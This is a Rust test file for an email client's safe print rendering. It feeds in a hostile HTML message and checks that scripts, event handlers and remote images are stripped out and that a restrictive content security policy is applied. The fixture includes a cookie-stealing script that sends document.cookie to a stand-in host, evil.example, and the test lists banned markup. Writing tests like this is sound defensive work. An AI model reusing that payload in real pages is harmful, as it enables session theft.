//! email-messaging › Safe Static Print Rendering, through the engine facade: the print page of
//! a hostile message, of a `Junk` message, and the print service port.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic, clippy::indexing_slicing)]

mod support;

use std::sync::{Arc, Mutex};

use support::{Adapters, FakeServer, Flavor, HOUR_MS, Harness, T0};
use vietmail_core_types::{
    AccountId, ErrorCode, MailboxRole, MessageId, PrintDocument, RequiredCapability, SafeFileName, UtcTimestamp,
};
use vietmail_engine::{Command, CommandResult, ReportKind};
use vietmail_ports::PrintService;

const ME: &str = "an@company.edu.vn";
const BOSS: &str = "truongphong@company.edu.vn";

/// What the OS print service was given.
#[derive(Default)]
struct RecordingPrinter(Mutex<Vec<(PrintDocument, String)>>);

impl PrintService for RecordingPrinter {
    fn print(&self, document: &PrintDocument, html: &str) -> Result<(), ErrorCode> {
        self.0.lock().unwrap().push((document.clone(), html.to_owned()));
        Ok(())
    }
}

/// An HTML message with a script, an event handler, a remote image, a table, a Cc and a file.
fn hostile(subject: &str) -> Vec<u8> {
    format!(
        "From: Trưởng phòng <{BOSS}>\r\nTo: {ME}\r\nCc: ke-toan@company.edu.vn\r\nSubject: {subject}\r\n\
         Message-ID: <{}@x>\r\nDate: Tue, 8 Dec 2026 08:00:00 +0700\r\nMIME-Version: 1.0\r\n\
         Content-Type: multipart/mixed; boundary=\"M\"\r\n\r\n--M\r\nContent-Type: text/html; charset=utf-8\r\n\r\n\
         <script>fetch('https://evil.example/'+document.cookie)</script>\
         <p onmouseover=\"x()\">Gửi em bảng <b>chi phí</b>:</p><img src=\"https://tracker.example/open.gif\" alt=\"logo\">\
         <table><tr><td>Hạng mục</td><td>Số tiền</td></tr><tr><td>Thiết bị</td><td>12.000.000</td></tr></table>\r\n\
         --M\r\nContent-Type: application/pdf\r\nContent-Disposition: attachment; filename=\"bao-gia.pdf\"\r\n\
         Content-Transfer-Encoding: base64\r\n\r\nJVBERi0xLjQK\r\n--M--\r\n",
        subject.replace(' ', "-")
    )
    .into_bytes()
}

async fn export(h: &Harness, account: AccountId, message: MessageId) -> (PrintDocument, String) {
    match h.exec(Command::ExportPrint { account, message }).await {
        CommandResult::Print { document, html } => (*document, html),
        other => panic!("{other:?}"),
    }
}

fn assert_static(html: &str) {
    let lower = html.to_ascii_lowercase();
    for banned in ["<script", "onmouseover", "document.cookie", "evil.example", "<iframe", "<object", "<form"] {
        assert!(!lower.contains(banned), "{banned} in the print page");
    }
    assert!(lower.contains("default-src 'none'"), "the page forbids every other load");
}

/// email-messaging › In một email thông thường và một email có cờ cô lập bảo mật (normal and Junk).
#[tokio::test(flavor = "multi_thread")]
async fn printing_keeps_headers_text_tables_and_file_names_but_no_code_or_unallowed_image() {
    let printer = Arc::new(RecordingPrinter::default());
    let h = Harness::with_adapters(Adapters { print_service: Some(printer.clone()), ..Adapters::default() });
    let server = FakeServer::new(Flavor::Jmap, ME);
    let a = h.add(ME, Flavor::Jmap.provider(), &server).await;
    server.deliver(hostile("Bao gia thiet bi"), &["Inbox"], UtcTimestamp::from_millis(T0 - HOUR_MS));
    h.sync(a).await;
    let id = h.by_subject(a, h.role(a, MailboxRole::Inbox), "Bao gia thiet bi").id;

    // Remote images not allowed: nothing to load.
    let (document, html) = export(&h, a, id).await;
    assert_static(&html);
    assert!(!html.contains("<img") && html.contains("img-src 'none'") && !html.contains("tracker.example"));
    assert!(html.contains("<span class=\"img\">[logo]</span>"), "the blocked image keeps its description");
    for expected in [
        "<h1>Bao gia thiet bi</h1>",
        "Trưởng phòng &lt;truongphong@company.edu.vn&gt;",
        "an@company.edu.vn",
        "<th>Cc:</th><td>ke-toan@company.edu.vn</td>",
        "08/12/2026 08:00 (UTC+07:00)",
        "<th>Tệp đính kèm:</th><td>bao-gia.pdf</td>",
        "<b>chi</b> <b>phí</b>",
        "<td><p>Thiết bị</p>",
        "<td><p>12.000.000</p>",
    ] {
        assert!(html.contains(expected), "{expected} missing from the print page:\n{html}");
    }
    assert_eq!(document.attachments, vec![SafeFileName::sanitize("bao-gia.pdf")]);
    assert_eq!(document.date, UtcTimestamp::from_millis(T0 + HOUR_MS), "Date: header, 08:00 +07:00");

    // The control: once the user allows the sender's images, the print page shows them too.
    h.exec(Command::AllowRemoteImages { account: a, sender: BOSS.into(), allow: true }).await;
    let (_, html) = export(&h, a, id).await;
    assert_static(&html);
    assert!(html.contains("<img src=\"https://tracker.example/open.gif\"") && html.contains("img-src https:;"));

    // In Junk the same allowed sender prints without any remote load.
    h.exec(Command::ReportMessage { account: a, message: id, kind: ReportKind::Spam }).await;
    let (_, html) = export(&h, a, id).await;
    assert_static(&html);
    assert!(!html.contains("<img") && html.contains("img-src 'none'"), "Junk never loads remote images");
    assert!(html.contains("<td><p>Thiết bị</p>") && html.contains("bao-gia.pdf"), "content still printed");

    // Printing hands exactly the exported page to the print service.
    let CommandResult::Print { html: printed, .. } = h.exec(Command::PrintMessage { account: a, message: id }).await else {
        panic!()
    };
    let jobs = printer.0.lock().unwrap();
    assert_eq!(jobs.len(), 1);
    assert_eq!(jobs[0].1, printed);
    assert_eq!(jobs[0].1, html);
    assert_eq!(jobs[0].0.subject, "Bao gia thiet bi");
}

#[tokio::test(flavor = "multi_thread")]
async fn without_a_print_service_printing_is_refused_but_export_works() {
    let h = Harness::new();
    let server = FakeServer::new(Flavor::Imap, ME);
    let a = h.add(ME, Flavor::Imap.provider(), &server).await;
    server.deliver(hostile("Thong bao"), &["INBOX"], UtcTimestamp::from_millis(T0 - HOUR_MS));
    h.sync(a).await;
    let id = h.by_subject(a, h.role(a, MailboxRole::Inbox), "Thong bao").id;

    assert_eq!(
        h.try_exec(Command::PrintMessage { account: a, message: id }).await,
        Err(ErrorCode::CapabilityMissing { capability: RequiredCapability::PrintService })
    );
    let (_, html) = export(&h, a, id).await;
    assert_static(&html);
    assert!(html.contains("<h1>Thong bao</h1>"));
}
